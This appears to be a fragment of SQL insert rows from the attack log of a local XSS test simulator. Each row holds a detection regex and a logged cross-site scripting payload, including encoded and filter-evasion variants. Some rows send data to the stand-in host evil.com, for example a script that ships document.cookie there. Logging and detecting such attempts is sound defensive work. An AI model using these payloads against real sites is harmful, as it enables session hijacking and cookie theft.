(3, 'SCRIPT_INJECTION', 'CRITICAL', '/javascript:.*alert/i', 'javascript:alert(\"XSS\")', 'payload_2', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(4, 'EVENT_HANDLER', 'CRITICAL', '/on\\w+\\s*=.*alert/i', '<img src=x onerror=alert(\"XSS\")>', 'payload_3', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(5, 'EVENT_HANDLER', 'CRITICAL', '/on\\w+\\s*=.*alert/i', '<div onmouseover=alert(\"XSS\")>Hover me</div>', 'payload_4', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(6, 'EVENT_HANDLER', 'CRITICAL', '/on\\w+\\s*=.*alert/i', '<body onload=alert(\"XSS\")>', 'payload_5', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(7, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '%3Cscript%3Ealert%28%22XSS%22%29%3C%2Fscript%3E', 'payload_6', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(8, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '&lt;script&gt;alert(\"XSS\")&lt;/script&gt;', 'payload_7', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(9, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '&#60;script&#62;alert(\"XSS\")&#60;/script&#62;', 'payload_8', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(10, 'SCRIPT_INJECTION', 'CRITICAL', '/javascript:.*alert/i', '<style>body{background:url(\"javascript:alert(\'XSS\')\")}</style>', 'payload_9', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(11, 'SCRIPT_INJECTION', 'CRITICAL', '/javascript:.*alert/i', '<div style=\"background:url(javascript:alert(\'XSS\'))\">', 'payload_10', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(12, 'EVENT_HANDLER', 'CRITICAL', '/on\\w+\\s*=.*alert/i', '<svg onload=alert(\"XSS\")>', 'payload_11', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(13, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '<svg><script>alert(\"XSS\")</script></svg>', 'payload_12', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(14, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '<iframe src=\"data:text/html,<script>alert(\'XSS\')</script>\">', 'payload_13', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(15, 'COOKIE_THEFT', 'CRITICAL', '/document\\.cookie/i', '<script>document.location=\"http://evil.com/steal.php?cookie=\"+document.cookie</script>', 'payload_14', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(16, 'GENERIC_XSS', 'CRITICAL', '/window\\.location/i', '<script>window.location=\"http://evil.com\"</script>', 'payload_15', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(17, 'GENERIC_XSS', 'MEDIUM', '/<form[^>]*>/i | /<input[^>]*>/i', '<form action=\"http://evil.com\"><input type=\"submit\" value=\"Click me\"></form>', 'payload_16', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(18, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', 'PHNjcmlwdD5hbGVydCgiWFNTIik8L3NjcmlwdD4=', 'payload_17', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(19, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '<ScRiPt>alert(\"XSS\")</ScRiPt>', 'payload_18', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(20, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '<script>alert(\"XSS\")\0</script>', 'payload_19', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(21, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '%3Cscript%3Ealert%28%22XSS%22%29%3C%2Fscript%3E', 'payload_20', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(22, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '<script>alert(\"XSS Test\")</script>', 'payload_0', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
(23, 'SCRIPT_INJECTION', 'MEDIUM', '/<script[^>]*>.*?<\\/script>/is | /<script[^>]*>/i', '<script src=\"http://evil.com/xss.js\"></script>', 'payload_1', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', 'jaNDkTO22oVw-qgEmynzjQV,So6iKwx6ieoPEuGoEiYZ1b-N', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 21:03:49', 1, 0),
